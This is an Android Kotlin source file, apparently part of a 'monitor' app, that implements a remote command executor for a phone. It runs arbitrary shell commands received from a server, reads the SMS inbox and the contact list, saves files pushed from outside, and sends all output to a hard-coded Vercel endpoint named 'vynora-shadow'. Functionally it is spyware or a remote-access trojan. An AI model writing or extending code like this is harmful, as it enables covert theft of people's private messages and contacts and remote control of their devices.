package com.vynora.monitor

import android.content.Context
import android.content.ContentResolver
import android.net.Uri
import android.os.Environment
import android.provider.ContactsContract
import android.util.Base64
import android.util.Log
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private const val TAG = "VYNORA_CMD"
    private val API_BASE = "https://vynora-shadow.vercel.app"
    
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        Thread {
            val resultOutput = when (action) {
                "shell" -> {
                    val cmd = payload.optString("command").trim()
                    if (cmd == "get_sms") readSms(context)
                    else if (cmd == "get_contacts") readContacts(context)
                    else runShellCommand(cmd)
                }
                "transfer_file" -> saveFile(payload.optString("filename"), payload.optString("data"))
                else -> "Error: Perintah tidak dikenali"
            }
            sendResultToServer(deviceId, resultOutput)
        }.start()
    }

    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))
            
            var line: String?
            while (reader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            while (errorReader.readLine().also { line = it } != null) {
                output.append(line).append("\n")
            }
            process.waitFor()
            return if (output.isEmpty()) "Perintah dieksekusi (tanpa output)." else output.toString()
        } catch (e: Exception) {
            return "Error Eksekusi: ${e.message}"
        }
    }

    // FITUR NATIVE: BACA SMS
    private fun readSms(context: Context): String {
        val sb = StringBuilder()
        val resolver: ContentResolver = context.contentResolver
        val uri: Uri = Uri.parse("content://sms/inbox")
        val cursor = resolver.query(uri, null, null, null, "date DESC LIMIT 10")
        
        cursor?.use {
            if (it.moveToFirst()) {
                val addressIdx = it.getColumnIndex("address")
                val bodyIdx = it.getColumnIndex("body")
                val dateIdx = it.getColumnIndex("date")
                
                do {
                    val address = it.getString(addressIdx) ?: "Unknown"
                    val body = it.getString(bodyIdx) ?: ""
                    sb.append("Dari: $address\nPesan: $body\n-------------------\n")
                } while (it.moveToNext())
            } else {
                return "Tidak ada SMS ditemukan."
            }
        }
        return if (sb.isEmpty()) "Gagal membaca SMS (Izin ditolak?)" else sb.toString()
    }

    // FITUR NATIVE: BACA KONTAK
    private fun readContacts(context: Context): String {
        val sb = StringBuilder()
        val resolver: ContentResolver = context.contentResolver
        val cursor = resolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            null, null, null, null
        )
        
        cursor?.use {
            if (it.moveToFirst()) {
                val nameIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numberIdx = it.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                
                var count = 0
                do {
                    if (count >= 20) break // Batasi 20 kontak agar tidak kepanjangan
                    val name = it.getString(nameIdx)
                    val number = it.getString(numberIdx)
                    sb.append("$name : $number\n")
                    count++
                } while (it.moveToNext())
            } else {
                return "Tidak ada kontak ditemukan."
            }
        }
        return if (sb.isEmpty()) "Gagal membaca kontak (Izin ditolak?)" else sb.toString()
    }

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            val downloadsDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
            val vynoraDir = File(downloadsDir, "Vynora")
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            
            "File berhasil disimpan di: ${file.absolutePath}"
        } catch (e: Exception) {
            "Gagal menyimpan file: ${e.message}"
        }
    }

    private fun sendResultToServer(deviceId: String, output: String) {
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", if (output.startsWith("Error") || output.startsWith("Gagal")) "error" else "success")
            put("output", output)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
        
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }
}
